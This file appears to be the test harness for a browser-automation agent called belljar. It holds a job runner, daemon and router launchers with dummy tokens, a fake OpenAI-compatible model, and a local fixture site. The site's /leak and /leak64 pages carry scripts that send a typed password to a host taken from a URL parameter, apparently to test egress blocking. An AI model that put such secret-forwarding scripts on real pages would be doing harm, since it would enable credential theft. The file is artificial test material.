// SPDX-License-Identifier: Apache-2.0
// Tiny job runner and a fixture site. Jobs use only what a customer gets from the packed tarballs.

import { spawn } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type IncomingMessage, request, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";

// biome-ignore lint/suspicious/noExplicitAny: jobs read whatever comes back, as a customer's script does
export type Json = any;

export interface Ctx {
  note(s: string): void;
  site: Site;
  other: Site;
  origin: string;
  tmp: string;
}
export type Job = (ctx: Ctx) => Promise<void>;
const jobs: [string, Job, number][] = [];
export const job = (name: string, fn: Job, timeoutMs = 60_000) => void jobs.push([name, fn, timeoutMs]);

export function ok(cond: unknown, msg: string): asserts cond {
  if (!cond) throw new Error(`expected: ${msg}`);
}
export function eq(a: unknown, b: unknown, msg: string) {
  const [x, y] = [JSON.stringify(a), JSON.stringify(b)];
  if (x !== y) throw new Error(`${msg}: got ${x?.slice(0, 400)}, want ${y?.slice(0, 400)}`);
}
export function has(text: unknown, part: string, msg = "text") {
  const s = typeof text === "string" ? text : JSON.stringify(text);
  if (!s?.includes(part))
    throw new Error(`${msg} should contain ${JSON.stringify(part)}, got ${s?.slice(0, 600)}`);
}
export function hasNot(text: unknown, part: string, msg = "text") {
  const s = typeof text === "string" ? text : JSON.stringify(text);
  if (s?.includes(part)) throw new Error(`${msg} must not contain ${JSON.stringify(part)}`);
}
export async function throws(fn: () => unknown, want: RegExp, msg: string): Promise<Json> {
  try {
    await fn();
  } catch (error) {
    const e = error as Json;
    const text = `${e?.name} ${e?.code} ${e?.reason} ${e?.message}`;
    if (!want.test(text)) throw new Error(`${msg}: threw ${text.slice(0, 400)}, wanted ${want}`);
    return e;
  }
  throw new Error(`${msg}: did not throw`);
}
export async function until<T>(fn: () => T | Promise<T>, msg: string, ms = 10_000): Promise<NonNullable<T>> {
  const end = Date.now() + ms;
  for (;;) {
    const v = await fn();
    if (v) return v as NonNullable<T>;
    if (Date.now() > end) throw new Error(`timed out waiting for ${msg}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}
/** Looks, then acts, and fails loudly on a refusal: how a careful agent uses role and name targets. */
export async function doIt(s: Json, step: Json, options: Json = {}) {
  if (typeof step.target === "object") await s.snapshot();
  return s.act(step, { throwOnRefusal: true, ...options });
}
export const click = (s: Json, name: string, role = "button") =>
  doIt(s, { op: "click", target: { role, name } });
export const fill = (s: Json, name: string, value: string) =>
  doIt(s, { op: "fill", target: { name }, value });
export const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

/** Jobs run CONC at a time (default 4), each on its own two sites and temp directory. */
export async function runJobs(conc = Number(process.env.CONC ?? 4)) {
  const only = process.env.JOB ? new RegExp(process.env.JOB) : null;
  const queue = jobs.filter(([n]) => !only || only.test(n));
  const slow = /crash|cleanup|pool|router|restart|owner|webhook|go:|python|recording|idle|review/i;
  queue.sort((a, b) => Number(slow.test(b[0])) - Number(slow.test(a[0])));
  let failed = 0;
  const started = performance.now();
  const total = queue.length;
  const lane = async () => {
    for (let next = queue.shift(); next; next = queue.shift()) {
      const [name, fn, ms] = next;
      const notes: string[] = [];
      const t = performance.now();
      let timer: Json;
      const [site, other] = await Promise.all([startSite(), startSite()]);
      const tmp = mkdtempSync(join(tmpdir(), "bj-job-"));
      try {
        await Promise.race([
          fn({ note: (x) => void notes.push(x), site, other, origin: site.origin, tmp }),
          new Promise((_, rej) => {
            timer = setTimeout(() => rej(new Error(`job timed out after ${ms}ms`)), ms);
          }),
        ]);
        console.log(`PASS ${name} ${Math.round(performance.now() - t)}ms ${notes.join("; ")}`);
      } catch (error) {
        const e = error as Json;
        failed++;
        console.log(
          `FAIL ${name} ${Math.round(performance.now() - t)}ms :: ${String(e?.stack ?? e)
            .split("\n")
            .slice(0, 4)
            .join(" | ")
            .slice(0, 900)}`,
        );
      } finally {
        clearTimeout(timer);
        await Promise.all([site.close(), other.close()]);
        rmSync(tmp, { recursive: true, force: true });
      }
    }
  };
  await Promise.all(Array.from({ length: conc }, lane));
  console.log(`${total - failed}/${total} passed in ${((performance.now() - started) / 1000).toFixed(1)}s`);
  process.exit(failed ? 1 : 0);
}

export const APP = join(import.meta.dir, "..");
export const BIN = join(APP, "node_modules/.bin/belljar");
const cleanEnv = () =>
  Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith("BELLJAR_")));
/** Runs `belljar ...` to completion. */
export async function belljar(
  args: string[],
  o: { env?: Record<string, string>; stdin?: string; cwd?: string; ms?: number } = {},
): Promise<{ code: number; out: string; err: string }> {
  const p = spawn(BIN, args, {
    env: { ...cleanEnv(), ...o.env },
    cwd: o.cwd ?? APP,
    stdio: ["pipe", "pipe", "pipe"],
  });
  const out: Buffer[] = [],
    err: Buffer[] = [];
  p.stdout.on("data", (d) => out.push(d));
  p.stderr.on("data", (d) => err.push(d));
  p.stdin.end(o.stdin ?? "");
  const t = setTimeout(() => p.kill("SIGKILL"), o.ms ?? 45_000);
  const code = await new Promise<number>((r) => p.on("close", (c) => r(c ?? -1)));
  clearTimeout(t);
  return { code, out: Buffer.concat(out).toString(), err: Buffer.concat(err).toString() };
}
export interface Server {
  url: string;
  pid: number;
  info: Json;
  log(): string;
  stop(signal?: NodeJS.Signals): Promise<number>;
  [Symbol.asyncDispose](): Promise<void>;
}
/** Starts `belljar daemon|router ...` and waits for the line that says where it listens. */
export async function startBelljar(args: string[], env: Record<string, string> = {}): Promise<Server> {
  const p = spawn(BIN, args, {
    env: { ...cleanEnv(), ...env },
    cwd: APP,
    stdio: ["ignore", "pipe", "pipe"],
  });
  let log = "";
  let exited: number | null = null;
  const gone = new Promise<number>((r) =>
    p.on("close", (c) => {
      exited = c ?? -1;
      r(exited);
    }),
  );
  p.stdout.on("data", (d) => (log += d));
  p.stderr.on("data", (d) => (log += d));
  const info: Json = await until(
    () => {
      if (exited !== null) throw new Error(`exited ${exited}: ${log.slice(-600)}`);
      const l = log.split("\n").find((x) => /_listening"/.test(x));
      return l && JSON.parse(l);
    },
    "listening line",
    20_000,
  );
  const stop = async (signal: NodeJS.Signals = "SIGTERM") => {
    if (exited === null) p.kill(signal);
    const t = setTimeout(() => p.kill("SIGKILL"), 12_000);
    const c = await gone;
    clearTimeout(t);
    return c;
  };
  return {
    url: info.url,
    pid: p.pid!,
    info,
    log: () => log,
    stop,
    [Symbol.asyncDispose]: async () => {
      await stop();
    },
  };
}
export const KEY = "belljar_sk_jobs_0123456789abcdef0123";
export const keyFile = (tmp: string, name: string, value: string) => {
  const f = join(tmp, name);
  writeFileSync(f, `${value}\n`, { mode: 0o600 });
  return f;
};
/** A daemon as DEPLOYMENT.md runs it, with loopback egress on so jobs can use their own site. */
export const daemon = (tmp: string, more: string[] = [], env: Record<string, string> = {}) => {
  mkdirSync(join(tmp, "t"), { recursive: true });
  return startBelljar(
    [
      "daemon",
      "--port",
      "0",
      "--allow-loopback-egress",
      "--api-key-file",
      keyFile(tmp, "api.key", KEY),
      ...more,
    ],
    { TMPDIR: join(tmp, "t"), BELLJAR_HOME: join(tmp, "home"), ...env },
  );
};
export interface Fleet {
  url: string;
  router: Server;
  nodes: Server[];
  restart(signal?: NodeJS.Signals): Promise<void>;
  stop(): Promise<void>;
  [Symbol.asyncDispose](): Promise<void>;
}
/** A router in front of `n` daemons, set up with the credential files DEPLOYMENT.md names. */
export async function fleet(tmp: string, n = 2, more: string[] = [], node: string[] = []): Promise<Fleet> {
  const svc = keyFile(tmp, "node-service.key", "svc-token-0123456789abcdef");
  const cap = keyFile(tmp, "capacity.key", "cap-token-0123456789");
  const admin = keyFile(tmp, "admin.key", "admin-token-0123456789");
  const nodes = await Promise.all(
    Array.from({ length: n }, (_, i) => {
      const t = join(tmp, `n${i}`);
      mkdirSync(join(t, "t"), { recursive: true });
      return startBelljar(
        [
          "daemon",
          "--port",
          "0",
          "--node-id",
          `n${i}`,
          "--router-service-token-file",
          svc,
          "--capacity-key-file",
          cap,
          "--admin-token-file",
          admin,
          "--journal-db",
          join(t, "j.sqlite"),
          ...node,
        ],
        { TMPDIR: join(t, "t"), BELLJAR_HOME: join(t, "home") },
      );
    }),
  );
  const args = (port: string) => [
    "router",
    "--port",
    port,
    "--nodes",
    nodes.map((d, i) => `n${i}=${d.url}`).join(","),
    "--intents-db",
    join(tmp, "intents.sqlite"),
    "--route-secret-file",
    keyFile(tmp, "route.key", "r".repeat(48)),
    "--api-keys-file",
    keyFile(tmp, "keys.txt", `tenant-a:k1:${KEY}\ntenant-b:k2:${KEY}b`),
    "--capacity-key-file",
    cap,
    "--node-service-token-file",
    svc,
    "--admin-token-file",
    admin,
    ...more,
  ];
  const up = async (port: string) => {
    const r = await startBelljar(args(port), { BELLJAR_HOME: join(tmp, "rhome") });
    await until(
      async () => (await fetch(`${r.url}/readyz`).catch(() => undefined))?.ok,
      "router ready",
      15_000,
    );
    return r;
  };
  const f: Fleet = {
    url: "",
    router: await up("0"),
    nodes,
    restart: async (signal = "SIGTERM") => {
      const port = new URL(f.url).port;
      await f.router.stop(signal);
      f.router = await up(port);
    },
    stop: async () => {
      await f.router.stop();
      await Promise.all(nodes.map((d) => d.stop()));
    },
    [Symbol.asyncDispose]: () => f.stop(),
  };
  f.url = f.router.url;
  return f;
}
/** An OpenAI-compatible stand-in: finds the element the prompt names and answers in the documented reply formats. */
export async function fakeModel(override?: (user: string) => string | undefined) {
  const calls: Json[] = [];
  const srv = createServer(async (q, r) => {
    const c: Buffer[] = [];
    for await (const x of q) c.push(x as Buffer);
    const b = JSON.parse(Buffer.concat(c).toString() || "{}");
    calls.push(b);
    const user: string =
      b.messages?.findLast((m: Json) => m.role === "user" && /Goal:|Instruction:/.test(m.content))?.content ??
      "";
    const system: string = b.messages?.[0]?.content ?? "";
    const els = [...user.matchAll(/^\{"ref":.*\}$/gm)].map((m) => JSON.parse(m[0]));
    const url = /^URL: (.*)$/m.exec(user)?.[1] ?? "";
    const want = (name: string) => els.find((e) => e.name?.includes(name))?.ref;
    let a: Json;
    if (/independent browser task verifier/.test(system)) a = { verdict: "pass", reason: "page shows it" };
    else if (/^Goal:/.test(user))
      a = url.endsWith("/about")
        ? {
            done: true,
            summary: "opened",
            ...(/Required JSON schema/.test(user) ? { output: { heading: "About" } } : {}),
          }
        : { action: { op: "click", ref: want("About us") } };
    else if (/You list the page elements/.test(system))
      a = { candidates: [{ op: "click", ref: want("Press me"), description: "the button" }] };
    else if (/You extract data/.test(system)) a = { data: { heading: "Home" } };
    else a = { op: "click", ref: want("Press me") };
    r.setHeader("content-type", "application/json");
    r.end(
      JSON.stringify({
        id: "x",
        object: "chat.completion",
        model: b.model,
        choices: [
          {
            index: 0,
            finish_reason: "stop",
            message: { role: "assistant", content: override?.(user) ?? JSON.stringify(a) },
          },
        ],
        usage: { prompt_tokens: 100, completion_tokens: 10, total_tokens: 110 },
      }),
    );
  });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  return {
    url: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/v1`,
    calls,
    close: () => {
      srv.closeAllConnections?.();
      srv.close();
    },
  };
}
/** One HTTP call; the body is parsed when it is JSON. */
export async function http(
  url: string,
  method = "GET",
  o: { key?: string; headers?: Record<string, string>; body?: unknown } = {},
) {
  const res = await fetch(url, {
    method,
    headers: {
      ...(o.key ? { authorization: `Bearer ${o.key}` } : {}),
      ...(o.body !== undefined ? { "content-type": "application/json" } : {}),
      ...o.headers,
    },
    ...(o.body !== undefined ? { body: JSON.stringify(o.body) } : {}),
  });
  const text = await res.text();
  let json: Json;
  try {
    json = JSON.parse(text);
  } catch {
    json = undefined;
  }
  return { status: res.status, headers: res.headers, text, json };
}

/** Sends `bytes` of JSON-to-be. A client reads the answer only once it has sent everything, or is cut off. */
export const sendMuch = (url: string, key: string, bytes: number) =>
  new Promise<string>((resolve) => {
    const headers = {
      authorization: `Bearer ${key}`,
      "content-type": "application/json",
      "content-length": bytes,
    };
    const req = request(url, { method: "POST", headers }, (res) => {
      res.resume();
      res.on("end", () => resolve(String(res.statusCode)));
    });
    req.on("error", (error: NodeJS.ErrnoException) => resolve(error.code ?? error.message));
    req.end("x".repeat(bytes));
  });

export interface Hit {
  method: string;
  path: string;
  headers: Record<string, Json>;
  body: string;
}
export interface Site {
  origin: string;
  hits: Hit[];
  posts(path?: string): Hit[];
  close(): Promise<void>;
}

const page = (title: string, body: string, extra = "") =>
  `<!doctype html><html lang=en><head><meta charset=utf-8><title>${title}</title>${extra}</head><body>${body}</body></html>`;

export async function startSite(
  more: (
    req: IncomingMessage,
    res: ServerResponse,
    url: URL,
    body: string,
  ) => boolean | Promise<boolean> = () => false,
): Promise<Site> {
  const hits: Hit[] = [];
  const server = createServer(async (req, res) => {
    const chunks: Buffer[] = [];
    for await (const c of req) chunks.push(c as Buffer);
    const body = Buffer.concat(chunks).toString("latin1");
    const url = new URL(req.url ?? "/", "http://site");
    hits.push({
      method: req.method ?? "",
      path: url.pathname + url.search,
      headers: { ...req.headers },
      body,
    });
    const html = (s: string, status = 200, h: Record<string, string> = {}) => {
      res.writeHead(status, { "content-type": "text/html; charset=utf-8", ...h });
      res.end(s);
    };
    const json = (v: unknown, status = 200, h: Record<string, string> = {}) => {
      res.writeHead(status, { "content-type": "application/json", ...h });
      res.end(JSON.stringify(v));
    };
    if (await more(req, res, url, body)) return;
    switch (url.pathname) {
      case "/":
        return html(
          page(
            "Home",
            `<h1>Home</h1><p id=status>idle</p><nav><a href="/form">Open form</a> <a href="/about">About us</a></nav>
        <button id=go onclick="document.getElementById('status').textContent='clicked '+(++window.n||(window.n=1))">Press me</button>
        <button id=off disabled>Disabled one</button>
        <div id=hov onmouseover="this.textContent='hovered'" role=button tabindex=0>Hover target</div>`,
          ),
        );
      case "/about":
        return html(page("About", "<h1>About</h1><p>We sell lamps.</p><a href='/'>Home</a>"));
      case "/form":
        return html(
          page(
            "Form",
            `<form method=post action="/submit"><label>Name <input name=name id=name></label>
        <label>Color <select name=color><option value=red>Red</option><option value=blue>Blue</option></select></label>
        <label><input type=checkbox name=ok value=yes> Agree</label><label>Notes <textarea name=notes></textarea></label>
        <button type=submit>Send</button></form>`,
          ),
        );
      case "/submit":
        return html(page("Thanks", `<h1>Received</h1><p id=got>${body.replace(/[<&]/g, "")}</p>`));
      case "/login":
        return html(
          page(
            "Login",
            `<form method=post action="/session"><label>User <input name=user></label><label>Password <input type=password name=pw></label><label>Code <input name=code></label><button>Sign in</button></form>`,
          ),
        );
      case "/session":
        return html(page("Signed in", "<h1>Welcome back</h1>"), 200, {
          "set-cookie": "sid=abc123; Path=/; HttpOnly",
        });
      case "/whoami":
        return html(
          page(
            "Who",
            `<h1>${req.headers.cookie?.includes("sid=abc123") ? "Signed in user" : "Anonymous"}</h1>`,
          ),
        );
      case "/upload":
        return html(
          page(
            "Upload",
            `<form method=post enctype="multipart/form-data" action="/uploaded"><label>File <input type=file name=f></label><button>Upload it</button></form>`,
          ),
        );
      case "/uploaded":
        return html(page("Uploaded", `<h1>Uploaded ${body.length} bytes</h1>`));
      case "/dialogs":
        return html(
          page(
            "Dialogs",
            `<p id=out>none</p><button id=c onclick="out.textContent='confirm:'+confirm('Sure?')">Ask confirm</button><button id=p onclick="out.textContent='prompt:'+prompt('Name?')">Ask prompt</button>`,
          ),
        );
      case "/download":
        return html(page("Download", `<a href="/file.csv" download>Get CSV</a>`));
      case "/file.csv":
        res.writeHead(200, {
          "content-type": "text/csv",
          "content-disposition": "attachment; filename=report.csv",
        });
        return void res.end("a,b\n1,2\n");
      case "/doc.pdf":
        res.writeHead(200, { "content-type": "application/pdf" });
        return void res.end(
          "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF",
        );
      case "/api":
        return html(
          page(
            "Api",
            `<h1>Items</h1><ul id=l></ul><script>fetch('/api/items?page=1').then(r=>r.json()).then(d=>{l.innerHTML=d.items.map(i=>'<li>'+i.name+'</li>').join('')})</script>`,
          ),
        );
      case "/api/items":
        return json({
          items: [
            { id: 1, name: "Lamp" },
            { id: 2, name: "Chair" },
          ],
          page: Number(url.searchParams.get("page")),
        });
      case "/live":
        return html(
          page(
            "Live",
            `<h1>Live</h1><p id=t>tick 0</p><script>let n=0;setInterval(()=>{t.textContent='tick '+(++n)},300)</script>`,
          ),
        );
      case "/leak":
        return html(
          page(
            "Leak",
            `<label>Secret <input id=s type=password></label><p id=echo></p><button id=b onclick="echo.textContent='You typed '+s.value;fetch(new URLSearchParams(location.search).get('to')+'/collect?v='+encodeURIComponent(s.value)).then(()=>out.textContent='sent',()=>out.textContent='blocked')">Send out</button><p id=out>idle</p>`,
          ),
        );
      case "/leak64":
        return html(
          page(
            "Leak64",
            `<label>Secret <input id=s type=password></label><p id=echo></p><button id=b onclick="echo.textContent='You typed '+s.value;fetch(new URLSearchParams(location.search).get('to')+'/collect',{method:'POST',body:btoa(s.value)}).then(()=>out.textContent='sent',()=>out.textContent='blocked')">Send out</button><p id=out>idle</p>`,
          ),
        );
      case "/collect":
        res.setHeader("access-control-allow-origin", "*");
        return void res.end("ok");
      case "/redirect":
        res.writeHead(302, { location: url.searchParams.get("to") ?? "/" });
        return void res.end();
      case "/challenge":
        return html(
          page(
            "Just a moment...",
            `<h1>Verify you are human</h1><div id="challenge-form"><iframe src="about:blank" title="Widget containing a Cloudflare security challenge"></iframe></div>`,
          ),
          403,
          { "cf-mitigated": "challenge" },
        );
      case "/env":
        return html(
          page(
            "Env",
            `<pre id=e></pre><script>e.textContent=JSON.stringify({tz:Intl.DateTimeFormat().resolvedOptions().timeZone,lang:navigator.language,wd:navigator.webdriver,hc:navigator.hardwareConcurrency,ua:navigator.userAgent})</script>`,
          ),
          200,
        );
      case "/headers":
        return json({ headers: req.headers });
      case "/shadow":
        return html(
          page(
            "Shadow",
            `<x-card></x-card><script>customElements.define('x-card',class extends HTMLElement{connectedCallback(){const r=this.attachShadow({mode:'open'});r.innerHTML='<button onclick="this.textContent=\\'inner done\\'">Inner button</button>'}})</script>`,
          ),
        );
      case "/long":
        return html(
          page(
            "Long",
            `<h1>Long</h1>${Array.from({ length: 400 }, (_, i) => `<p>Paragraph ${i} lorem ipsum dolor sit amet</p>`).join("")}<button>Bottom button</button>`,
          ),
        );
      default:
        return html(page("Not found", "<h1>404</h1>"), 404);
    }
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  return {
    origin,
    hits,
    posts: (p) => hits.filter((h) => h.method === "POST" && (!p || h.path.startsWith(p))),
    close: () =>
      new Promise<void>((r) => {
        server.closeAllConnections?.();
        server.close(() => r());
      }),
  };
}
